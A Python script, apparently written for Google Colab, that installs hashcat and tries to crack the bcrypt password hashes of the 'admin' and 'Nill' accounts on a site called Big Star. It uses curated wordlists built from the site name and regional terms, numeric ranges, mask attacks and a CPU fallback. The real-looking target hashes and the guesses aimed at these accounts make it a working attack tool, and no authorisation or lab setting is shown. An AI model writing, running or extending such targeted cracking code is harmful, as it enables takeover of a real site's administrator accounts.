#!/usr/bin/env python3
# =============================================================================
# Big Star admin bcrypt crack — Colab-friendly Python runner
#
#   !python3 colab_crack_admin.py
#
# Targets:
#   admin      -> unknown
#   Nill       -> unknown
#   @Baby123   -> known "@Baby123"  (pipeline sanity check)
#
# It installs hashcat (CUDA/OpenCL), then STREAMS candidates via --stdin,
# so millions of candidates never hit disk. Falls back to CPU bcrypt if
# hashcat cannot be installed.
# =============================================================================

import os, sys, subprocess, shutil, time, itertools, string, random

WORK = "/content/bs_crack"
TARGETS = os.path.join(WORK, "targets.txt")
POT = os.path.join(WORK, "admin.potfile")

HASHES = {
    "admin": "$2y$10$HN7mmZGQHOqoEEonsa6RFOCpztPd86NGwrs5eHPe4J1EqHquCtjH6",
    "Nill": "$2y$10$RXKecYjQGX19Bz.3pOsBZODvWEXDQmOnZPNAUe2Ld0C6XeMKoqsAG",
    "@Baby123": "$2y$10$jqgD4G0m92uvDwOIbqdt1.YNCBMSOR4w6VY8OhSJSCxbzuzKXRD8K",
}


def sh(cmd, **kw):
    print("+", " ".join(cmd), flush=True)
    return subprocess.run(cmd, **kw)


def setup_dirs():
    os.makedirs(WORK, exist_ok=True)
    with open(TARGETS, "w", encoding="utf-8", newline="\n") as f:
        f.write("\n".join(HASHES.values()) + "\n")
    print("targets:", len(HASHES), "->", TARGETS)


def install_hashcat():
    os.environ["DEBIAN_FRONTEND"] = "noninteractive"
    if shutil.which("hashcat"):
        return True

    # fix stale mirrors first, then install with retries
    for attempt in range(2):
        sh(["apt-get", "update", "-y"], check=False)
        r = sh(["apt-get", "install", "-y", "--fix-missing",
                "hashcat", "ocl-icd-libopencl1"], check=False)
        if shutil.which("hashcat"):
            break
        time.sleep(3)

    # NVIDIA ICD so hashcat sees the T4
    if shutil.which("hashcat"):
        out = subprocess.run(["bash", "-lc", "ldconfig -p | grep libnvidia-opencl.so.1 || true"],
                             capture_output=True, text=True).stdout.strip()
        if out:
            lib = out.split()[-1]
            os.makedirs("/etc/OpenCL/vendors", exist_ok=True)
            with open("/etc/OpenCL/vendors/nvidia.icd", "w") as f:
                f.write(lib + "\n")
            print("NVIDIA ICD:", lib)
        else:
            print("No libnvidia-opencl; trying PoCL (CPU) as fallback")
            sh(["apt-get", "install", "-y", "pocl-opencl-icd"], check=False)
        print(subprocess.run(["hashcat", "-I"], capture_output=True, text=True).stdout[:1200])
    return bool(shutil.which("hashcat"))


# ---------------------------------------------------------------------------
# candidate generators (lazy, millions possible)
# ---------------------------------------------------------------------------

BASES = ["admin", "Admin", "ADMIN", "administrator", "Administrator",
         "Nill", "nill", "NILL", "nil", "Nil",
         "bigstar", "Bigstar", "BigStar", "bigstarvoice", "Bigstarvoice",
         "kingstar", "fairystar", "star", "voice", "root", "superadmin",
         "baby", "Baby", "lafanga", "pk", "bd"]

SEPS = ["", "@", "#", "_", ".", "-"]
SMALL_TAILS = [""] + [str(i) for i in range(0, 1000)] + [str(y) for y in range(1980, 2027)] + [
    "1234", "12345", "123456", "1234567", "786", "786786", "007", "000", "111", "321", "999",
    "2024", "2025", "2026", "!", "@", "#", "$", "@123", "@1234", "@786", "#786", "!@#",
]
EXTRAS = ["Pakistan", "pakistan", "Bangladesh", "bangladesh", "Dhaka", "Karachi", "Lahore",
          "Bigstar@786", "Bigstar@123", "Admin@786", "Nill@786", "Bigstar@2024",
          "Bigstar@2025", "Bigstar@2026", "@Baby123", "@baby123"]


def curated():
    seen = set()
    for b in BASES:
        for s in SEPS:
            for t in SMALL_TAILS:
                w = b + s + t
                if w not in seen:
                    seen.add(w)
                    yield w
    for w in EXTRAS:
        if w not in seen:
            seen.add(w)
            yield w
    # leet
    lut = str.maketrans({"a": "@", "e": "3", "i": "1", "l": "1", "o": "0", "s": "5", "t": "7"})
    for b in ["admin", "nill", "bigstar", "bigstarvoice", "superadmin"]:
        for base in {b, b.translate(lut), b.capitalize(), b.translate(lut).capitalize()}:
            for t in ["", "123", "1234", "@123", "@1234", "786", "@786", "2024", "2025", "2026"]:
                w = base + t
                if w not in seen:
                    seen.add(w)
                    yield w


def numeric_ranges(bases, max_number=1_000_000):
    for b in bases:
        for i in range(max_number):
            yield "%s%d" % (b, i)


def mask_candidates():
    # optional local mask generation if hashcat is unavailable
    for prefix in ["admin", "Admin", "Nill", "nill"]:
        for i in itertools.product(string.digits, repeat=4):
            yield prefix + "".join(i)


# ---------------------------------------------------------------------------
# hashcat runners
# ---------------------------------------------------------------------------

HC_BASE = ["hashcat", "-m", "3200", "--potfile-path", POT,
           "--status", "--status-timer", "30", "-w", "3", "--force"]


def hc_stdin(gen, label, runtime, limit=None):
    print("\n== %s (stdin) ==" % label, flush=True)
    cmd = HC_BASE + [TARGETS, "--stdin", "--runtime", str(runtime)]
    p = subprocess.Popen(cmd, stdin=subprocess.PIPE, text=True, bufsize=1)
    sent = 0
    t0 = time.time()
    try:
        for w in gen:
            if limit and sent >= limit:
                break
            p.stdin.write(w + "\n")
            sent += 1
            if sent % 20000 == 0 and p.poll() is not None:
                break
    except (BrokenPipeError, OSError):
        pass
    finally:
        try:
            p.stdin.close()
        except Exception:
            pass
        p.wait()
    print("%s: sent %d candidates in %.0fs" % (label, sent, time.time() - t0), flush=True)


def hc_mask(mask, runtime):
    print("\n== mask %s ==" % mask, flush=True)
    subprocess.run(HC_BASE + [TARGETS, "-a", "3", mask, "--runtime", str(runtime)], check=False)


def cracked():
    r = subprocess.run(["hashcat", "-m", "3200", TARGETS, "--show", "--potfile-path", POT],
                       capture_output=True, text=True)
    return r.stdout.strip()


# ---------------------------------------------------------------------------
# CPU fallback (slow, bounded) — only if hashcat is missing
# ---------------------------------------------------------------------------

def cpu_fallback():
    try:
        import bcrypt
    except ImportError:
        sh([sys.executable, "-m", "pip", "install", "-q", "bcrypt"], check=False)
        import bcrypt

    import multiprocessing as mp
    hashes = [(u, h.encode()) for u, h in HASHES.items()]

    def check(w):
        for u, h in hashes:
            try:
                if bcrypt.checkpw(w.encode(), h):
                    return (u, w)
            except Exception:
                pass
        return None

    print("\n== CPU fallback (bcrypt, 4 cores ~40 checks/s) ==", flush=True)
    budget = 600
    t0 = time.time()
    with mp.Pool(max(1, mp.cpu_count())) as pool:
        for res in pool.imap_unordered(check, curated(), chunksize=64):
            if res:
                print("MATCH:", res[0], "=", res[1], flush=True)
                return res
            if time.time() - t0 > budget:
                print("time budget reached", flush=True)
                break
    return None


def main():
    setup_dirs()
    if not install_hashcat():
        print("\nhashcat unavailable — running CPU fallback")
        cpu_fallback()
        return

    print("\n== known-good check: @Baby123 = @Baby123 ==")
    hc_stdin(iter(["@Baby123"]), "sanity", 60)
    print(cracked() or "(nothing cracked yet)")

    hc_stdin(curated(), "curated wordlist", 900)
    hc_stdin(numeric_ranges(["admin", "Admin", "ADMIN", "Nill", "nill", "NILL",
                             "bigstar", "Bigstar", "Bigstarvoice"], 1_000_000),
             "base + 0..999999", 1800, limit=4_000_000)

    for m in ["admin?d?d?d?d", "Admin?d?d?d?d", "Nill?d?d?d?d", "nill?d?d?d?d",
              "admin?d?d?d?d?d", "Nill?d?d?d?d?d", "admin@?d?d?d", "Nill@?d?d?d",
              "admin?d?d?d?d!", "Nill?d?d?d?d!"]:
        hc_mask(m, 600)

    print("\n== FINAL ==")
    out = cracked()
    print(out if out else "no hashes cracked")
    print("\nPotfile:", POT)
    if "@Baby123" not in out:
        print("NOTE: the @Baby123 sanity hash did not crack — GPU/OpenCL is probably not working.")


if __name__ == "__main__":
    main()
